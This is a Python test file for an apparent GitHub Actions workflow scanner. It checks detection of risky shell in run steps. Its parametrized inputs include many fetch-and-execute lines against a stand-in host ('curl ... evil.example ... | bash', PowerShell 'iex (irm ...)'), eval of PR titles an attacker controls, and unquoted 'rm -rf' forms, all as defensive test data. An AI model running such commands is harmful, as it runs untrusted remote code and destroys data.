"""PW-I8: shell hygiene checks (PW-SH-*) over run: blocks."""
import json
import time

import pytest

import pipewatch
from conftest import run_cli, write_workflow

TITLE = "${{ github.event.pull_request.title }}"


def _docs(steps=None, *, jobs=None, on="pull_request", path="wf.yml",
          env=None, permissions=None):
    if jobs is None:
        jobs = {"j": {"runs-on": "ubuntu-latest", "steps": steps or []}}
    doc = {"on": on, "jobs": jobs}
    if env is not None:
        doc["env"] = env
    if permissions is not None:
        doc["permissions"] = permissions
    return {path: doc}


def _sh(steps=None, *, jobs=None, env=None, shellcheck=False, warnings=None):
    return pipewatch._check_shell_hygiene(
        _docs(steps, jobs=jobs, env=env), shellcheck=shellcheck,
        warnings=warnings)


# ── rule 1: remote-code pipes ───────────────────────────────────────────────

@pytest.mark.parametrize("run", [
    "curl -fsSL https://evil.example/x.sh | bash",
    "wget -qO- https://evil.example/x | sh",
    "curl -s https://evil.example/x -o - | sh",
    "curl -s https://evil.example/x | sudo bash",
    "curl -s https://evil.example/x | python3 -",
    "iwr https://evil.example/x | iex",
    "curl -s https://evil.example/x | xargs bash",
    "iex (irm https://evil.example/x)",
    "iex (iwr https://evil.example/x)",
    "bash <(curl -s https://evil.example/x)",
    'bash -c "$(curl -s https://evil.example/x)"',
])
def test_download_piped_to_interpreter_is_high(run):
    findings = _sh([{"run": run}])
    assert len(findings) == 1, run
    assert findings[0]["severity"] == "HIGH", run
    assert findings[0]["category"] == "script-injection", run
    assert ("pipe" in findings[0]["evidence"]
            or "substitution" in findings[0]["evidence"])


@pytest.mark.parametrize("run", [
    "curl -s https://example.com/x -o out.sh",
    "wget -q https://example.com/x",
    "echo hi | bash",
    "cat script.sh | bash",
    'echo "curl https://x | bash"',
    "curl -s https://x | grep bash",
    "# curl https://x | bash",
    "bash script.sh",
])
def test_download_without_execution_is_clean(run):
    assert _sh([{"run": run}]) == [], run


def test_pipe_reason_names_the_pipe():
    finding = _sh([{"run": "curl -s https://x | sh"}])[0]
    assert "curl | sh" in finding["evidence"]


@pytest.mark.parametrize("run", [
    "curl x |& bash",                  # |& must not be cut at the &
    "curl x |&\nbash",                 # |& continuation
    "curl x 2>&1 | bash",              # redirect & is not a command separator
    "curl x | sudo -E bash",           # prefix options are transparent
    "curl x | xargs -0 bash",
    "curl x | env -i bash",
    "curl x | sudo -u root bash",      # option value is not the command
    "curl -s https://x |\nbash",       # bare-| continuation
    "(curl -s x) | bash",              # download in a subshell source
    "$(curl -s x) | bash",             # download in a substitution source
    "{ curl -s x; } | bash",           # brace group spanning a ;
    "echo $(curl -s x) | bash",
])
def test_pipeline_variants_are_detected(run):
    findings = _sh([{"run": run}])
    assert len(findings) == 1, run
    assert findings[0]["severity"] == "HIGH", run
    assert "| bash" in findings[0]["evidence"], run


def test_semicolon_does_not_carry_a_download_into_the_next_command():
    assert _sh([{"run": "curl x; bash script.sh"}]) == []


def test_literal_argument_is_not_a_pipeline_source():
    assert _sh([{"run": "echo curl | bash"}]) == []


@pytest.mark.parametrize("run", [
    "sleep 5 & curl -s x | bash",
    "true & curl -s x | bash",
    "curl x | bash & echo done",
])
def test_background_separator_does_not_hide_the_pipe(run):
    findings = _sh([{"run": run}])
    assert len(findings) == 1, run
    assert findings[0]["severity"] == "HIGH", run
    assert "pipe: curl | bash" in findings[0]["evidence"], run


def test_background_separator_does_not_create_a_fake_pipe():
    assert _sh([{"run": "curl x & bash script.sh"}]) == []


def test_backtick_substitution_evidence_is_balanced():
    finding = _sh([{"run": "bash `curl -s x`"}])[0]
    assert "substitution: bash `curl" in finding["evidence"]
    assert finding["evidence"].count("`") == 2


# ── rule 2: eval of variable / command substitution ─────────────────────────

def test_eval_of_variable_is_medium():
    findings = _sh([{"run": 'eval "$CMD"'}])
    assert len(findings) == 1
    assert findings[0]["severity"] == "MEDIUM"
    assert "$CMD" in findings[0]["evidence"]


def test_eval_of_command_substitution_is_medium():
    findings = _sh([{"run": "eval $(date)"}])
    assert len(findings) == 1
    assert findings[0]["severity"] == "MEDIUM"
    assert "command substitution" in findings[0]["evidence"]


def test_eval_of_downloaded_substitution_is_high():
    findings = _sh([{"run": "eval $(curl -s https://x)"}])
    assert len(findings) == 1
    assert findings[0]["severity"] == "HIGH"


def test_eval_of_tainted_env_var_is_high():
    findings = _sh([{"run": 'eval "$T"', "env": {"T": TITLE}}])
    assert len(findings) == 1
    assert findings[0]["severity"] == "HIGH"
    assert "github.event.pull_request.title" in findings[0]["evidence"]


def test_eval_of_in_run_tainted_var_is_high():
    run = f'CMD="{TITLE}"\neval "$CMD"'
    findings = _sh([{"run": run}])
    assert len(findings) == 1
    assert findings[0]["severity"] == "HIGH"


def test_eval_of_direct_expression_is_high():
    findings = _sh([{"run": 'eval "${{ github.event.issue.title }}"'}])
    assert len(findings) == 1
    assert findings[0]["severity"] == "HIGH"


@pytest.mark.parametrize("run", [
    "eval 'ls -l'",
    'eval "ls -l"',
    "eval ls -l",
    "# eval $CMD",
    "evalsomething $CMD",
])
def test_eval_of_literal_is_clean(run):
    assert _sh([{"run": run}]) == [], run


@pytest.mark.parametrize("run", [
    'export CMD="${{ github.event.issue.title }}"\neval "$CMD"',
    'local CMD="${{ github.event.issue.title }}"\neval "$CMD"',
    'declare -x CMD="${{ github.event.issue.title }}"\neval "$CMD"',
    'X=$(curl -s https://x)\neval "$X"',
])
def test_declared_or_downloaded_assignment_taints_eval(run):
    findings = _sh([{"run": run}])
    assert len(findings) == 1, run
    assert findings[0]["severity"] == "HIGH", run


@pytest.mark.parametrize("run,ref", [
    ('eval "$@"', "$@"),
    ('eval "$1"', "$1"),
])
def test_eval_of_positional_parameter_is_medium(run, ref):
    findings = _sh([{"run": run}])
    assert len(findings) == 1
    assert findings[0]["severity"] == "MEDIUM"
    assert ref in findings[0]["evidence"]


# ── rule 3: unquoted expansion in destructive commands ─────────────────────

@pytest.mark.parametrize("run", [
    "rm -rf $DIR",
    "rm -rf ${DIR}/build",
    "rm -rf $DIR/*",
    "chmod -R $MODE file",
    "chown -R $OWNER file",
    "mv $A $B",
    "cp $A $B",
    "find $DIR -name '*.tmp' -delete",
    "find $DIR -exec rm {} +",
    "sudo rm -rf $DIR",
])
def test_unquoted_expansion_in_destructive_command_is_medium(run):
    findings = _sh([{"run": run}])
    assert len(findings) == 1, run
    assert findings[0]["severity"] == "MEDIUM", run
    assert "unquoted" in findings[0]["evidence"], run


@pytest.mark.parametrize("run", [
    'rm -rf "$DIR"',
    "rm -rf '${DIR}'",
    'find "$DIR" -name "*.tmp" -delete',
    "echo $DIR",
    "rm -rf build",
    "# rm -rf $DIR",
    'echo "rm -rf $DIR"',
    "find $DIR -name '-delete'",
])
def test_quoted_or_non_destructive_expansion_is_clean(run):
    assert _sh([{"run": run}]) == [], run


@pytest.mark.parametrize("run", [
    "find $DIR -exec sh -c 'rm -f {}' \\;",
    "find $DIR -exec bash -c 'rm -rf $1' _ {} +",
    "rm -rf $(cat list)",
    "rm -rf `cat list`",
])
def test_destructive_forms_with_unquoted_source_are_flagged(run):
    findings = _sh([{"run": run}])
    assert len(findings) == 1, run
    assert findings[0]["severity"] == "MEDIUM", run
    assert "unquoted" in findings[0]["evidence"], run


# ── rule 4: sudo ────────────────────────────────────────────────────────────

def test_sudo_is_low_with_permission_category():
    findings = _sh([{"run": "sudo apt-get install -y jq"}])
    assert len(findings) == 1
    assert findings[0]["severity"] == "LOW"
    assert findings[0]["category"] == "permission-misconfig"
    assert "sudo" in findings[0]["evidence"]


@pytest.mark.parametrize("run", [
    "echo sudo",
    'echo "sudo make me a sandwich"',
    "# sudo apt-get install x",
])
def test_sudo_only_as_data_is_clean(run):
    assert _sh([{"run": run}]) == [], run


def test_sudo_merges_with_other_reasons():
    findings = _sh([{"run": "sudo rm -rf $DIR"}])
    assert len(findings) == 1
    assert findings[0]["severity"] == "MEDIUM"
    assert findings[0]["category"] == "script-injection"
    assert "sudo" in findings[0]["evidence"]
    assert "unquoted" in findings[0]["evidence"]


# ── rule 5: cd injection, deduped against PW-09 ────────────────────────────

def test_direct_dangerous_cd_is_left_to_pw09():
    docs = _docs([{"run": f'cd "{TITLE}"'}])
    assert pipewatch._check_shell_hygiene(docs) == []
    assert len(pipewatch._check_script_injection(docs)) == 1


def test_env_tainted_cd_is_left_to_pw09():
    docs = _docs([{"run": 'cd "$T"', "env": {"T": TITLE}}])
    assert pipewatch._check_shell_hygiene(docs) == []
    assert len(pipewatch._check_script_injection(docs)) == 1


def test_env_context_cd_is_left_to_pw09():
    docs = _docs([{"run": 'cd "${{ env.T }}"', "env": {"T": TITLE}}])
    assert pipewatch._check_shell_hygiene(docs) == []


def test_cd_into_in_run_tainted_dir_is_high():
    run = f'DIR="{TITLE}"\ncd "$DIR"'
    findings = _sh([{"run": run}])
    assert len(findings) == 1
    assert findings[0]["severity"] == "HIGH"
    assert "cd:" in findings[0]["evidence"]


def test_cd_of_safe_dir_is_clean():
    assert _sh([{"run": 'cd "$SAFE_DIR"'}]) == []


def test_safe_reassignment_shadows_env_taint():
    run = 'T="static"\ncd "$T"'
    docs = _docs([{"run": run, "env": {"T": TITLE}}])
    assert pipewatch._check_shell_hygiene(docs) == []


# ── merged output, ordering, caps, hostile input ───────────────────────────

def test_reasons_merge_into_one_finding_per_step():
    findings = _sh([{"run": "eval $X\nsudo rm -rf $DIR\ncurl -s https://x | sh"}])
    assert len(findings) == 1
    assert findings[0]["severity"] == "HIGH"
    evidence = findings[0]["evidence"]
    for needle in ("eval", "sudo", "unquoted", "pipe"):
        assert needle in evidence, needle


def test_evidence_renders_special_parameters_once():
    finding = _sh([{"run": "rm -rf $@"}])[0]
    assert "rm $@" in finding["evidence"]
    assert "$$@" not in finding["evidence"]


def test_sudo_evidence_names_the_real_command():
    finding = _sh([{"run": "sudo -E bash -c true"}])[0]
    assert "sudo: bash" in finding["evidence"]
    assert "-e" not in finding["evidence"].lower()


def test_iex_evidence_keeps_the_written_form():
    finding = _sh([{"run": "iex (irm https://x)"}])[0]
    assert "(irm" in finding["evidence"]
    assert "<(irm" not in finding["evidence"]


def test_evidence_is_deterministic_across_hash_seeds(repo):
    write_workflow(repo, "det.yml", """\
name: det
on: pull_request
jobs:
  j:
    runs-on: ubuntu-latest
    steps:
      - env:
          A: ${{ github.event.issue.title }}
          B: ${{ github.head_ref }}
        run: |
          CMD="$A $B"
          eval "$CMD"
""")
    evidences = set()
    for seed in ("0", "1", "2", "3", "4", "5"):
        res = run_cli("static", "--json", str(repo),
                      env={"PYTHONHASHSEED": seed})
        report = json.loads(res.stdout)
        sh = [f for f in report["findings"] if f["id"].startswith("PW-SH-")]
        assert len(sh) == 1
        evidences.add(sh[0]["evidence"])
    assert len(evidences) == 1


def test_native_fields_and_location():
    finding = _sh([{"run": "rm -rf $DIR"}], jobs={
        "build": {"runs-on": "ubuntu-latest",
                  "steps": [{"name": "clean up", "run": "rm -rf $DIR"}]}})[0]
    assert finding["id"] == "PW-SH-001"
    assert finding["location"] == "wf.yml::build::step[0]"
    assert finding["workflow"] == "wf.yml"
    assert finding["step"] == "build::step[0]"
    assert "clean up" in finding["evidence"]


def test_deterministic_ordering():
    jobs = {
        "z": {"runs-on": "ubuntu-latest", "steps": [{"run": "sudo true"}]},
        "a": {"runs-on": "ubuntu-latest",
              "steps": [{"run": "rm -rf $X"}, {"run": "curl x | bash"}]},
    }
    findings = _sh(jobs=jobs)
    assert [f["id"] for f in findings] == [
        "PW-SH-001", "PW-SH-002", "PW-SH-003"]
    assert [f["location"] for f in findings] == [
        "wf.yml::a::step[0]", "wf.yml::a::step[1]", "wf.yml::z::step[0]"]
    assert findings == _sh(jobs=jobs)


def test_findings_cap():
    steps = [{"run": "rm -rf $DIR"} for _ in range(pipewatch._MAX_SH_FINDINGS + 5)]
    findings = _sh(steps)
    assert len(findings) == pipewatch._MAX_SH_FINDINGS
    assert "finding cap" in findings[-1]["evidence"]


def test_hostile_input_is_bounded():
    hostile = ('"$(" ' * 50000) + ("|" * 200000) + ("\nA=${" * 20000)
    start = time.monotonic()
    findings = _sh([{"run": hostile}])
    elapsed = time.monotonic() - start
    assert elapsed < 1.0
    assert isinstance(findings, list)


# ── optional shellcheck backend ────────────────────────────────────────────

def test_shellcheck_absent_is_a_warning_not_a_finding(monkeypatch):
    monkeypatch.setattr(pipewatch, "_shellcheck_binary", lambda: None)
    warnings = []
    findings = _sh([{"run": "echo hi"}], shellcheck=True, warnings=warnings)
    assert findings == []
    assert any("not found" in w for w in warnings)


def test_shellcheck_is_never_run_by_default(monkeypatch):
    def boom():
        raise AssertionError("shellcheck must not be probed by default")
    monkeypatch.setattr(pipewatch, "_shellcheck_binary", boom)
    assert _sh([{"run": "echo hi"}]) == []


def test_shellcheck_error_rows_map_to_medium(monkeypatch):
    rows = [
        {"level": "error", "code": 2086, "line": 2,
         "message": "Double quote to prevent globbing."},
        {"level": "warning", "code": 2034, "line": 3, "message": "ignored"},
        {"level": "style", "code": 2006, "line": 4, "message": "ignored"},
    ]
    monkeypatch.setattr(pipewatch, "_shellcheck_binary", lambda: "/fake")
    monkeypatch.setattr(pipewatch, "_shellcheck_run",
                        lambda binary, script, timeout: (rows, None))
    findings = _sh([{"run": "echo $X"}], shellcheck=True)
    assert len(findings) == 1
    assert findings[0]["severity"] == "MEDIUM"
    assert "SC2086" in findings[0]["evidence"]
    assert "SC2034" not in findings[0]["evidence"]


def test_shellcheck_invalid_json_is_a_warning(monkeypatch):
    class Proc:
        returncode = 0
        stdout = "not json"
        stderr = ""
    monkeypatch.setattr(pipewatch, "_shellcheck_binary", lambda: "/fake")
    monkeypatch.setattr(pipewatch.subprocess, "run", lambda *a, **k: Proc())
    warnings = []
    findings = _sh([{"run": "echo hi"}], shellcheck=True, warnings=warnings)
    assert findings == []
    assert any("invalid JSON" in w for w in warnings)


def test_shellcheck_timeout_is_a_warning(monkeypatch):
    def timeout(*args, **kwargs):
        raise pipewatch.subprocess.TimeoutExpired(cmd="shellcheck", timeout=1)
    monkeypatch.setattr(pipewatch, "_shellcheck_binary", lambda: "/fake")
    monkeypatch.setattr(pipewatch.subprocess, "run", timeout)
    warnings = []
    findings = _sh([{"run": "echo hi"}], shellcheck=True, warnings=warnings)
    assert findings == []
    assert any("timed out" in w for w in warnings)


def test_shellcheck_non_dict_rows_are_ignored(monkeypatch):
    rows = ["nope", None, 42,
            {"level": "error", "code": 2086, "line": 1,
             "message": "quote it"}]
    monkeypatch.setattr(pipewatch, "_shellcheck_binary", lambda: "/fake")
    monkeypatch.setattr(pipewatch, "_shellcheck_run", lambda *a: (rows, None))
    findings = _sh([{"run": "echo $X"}], shellcheck=True)
    assert len(findings) == 1
    assert "SC2086" in findings[0]["evidence"]


def test_shellcheck_size_cap_skips_the_block(monkeypatch):
    called = []
    monkeypatch.setattr(pipewatch, "_shellcheck_binary", lambda: "/fake")
    monkeypatch.setattr(pipewatch, "_shellcheck_run",
                        lambda *a: called.append(a) or ([], None))
    big = "echo hi\n" * (pipewatch._MAX_SHCHECK_BYTES // 8 + 10)
    warnings = []
    findings = _sh([{"run": big}], shellcheck=True, warnings=warnings)
    assert findings == []
    assert called == []
    assert any("larger than" in w for w in warnings)


def test_shellcheck_real_binary_if_available():
    if pipewatch._shellcheck_binary() is None:
        pytest.skip("shellcheck not installed")
    findings = _sh([{"run": 'echo "unterminated'}], shellcheck=True)
    assert findings and findings[0]["severity"] == "MEDIUM"


# ── CLI ────────────────────────────────────────────────────────────────────

def test_static_shellcheck_flag_accepted(repo):
    res = run_cli("static", "--json", "--shellcheck", str(repo),
                  env={"PATH": "/nonexistent"})
    assert res.returncode in (0, 1), res.stderr
    report = json.loads(res.stdout)
    assert any("shellcheck" in w for w in report.get("warnings", []))


def test_static_shellcheck_env_accepted(repo):
    res = run_cli("static", "--json", str(repo),
                  env={"PATH": "/nonexistent", "PIPEWATCH_SHELLCHECK": "1"})
    assert res.returncode in (0, 1), res.stderr
    report = json.loads(res.stdout)
    assert any("shellcheck" in w for w in report.get("warnings", []))
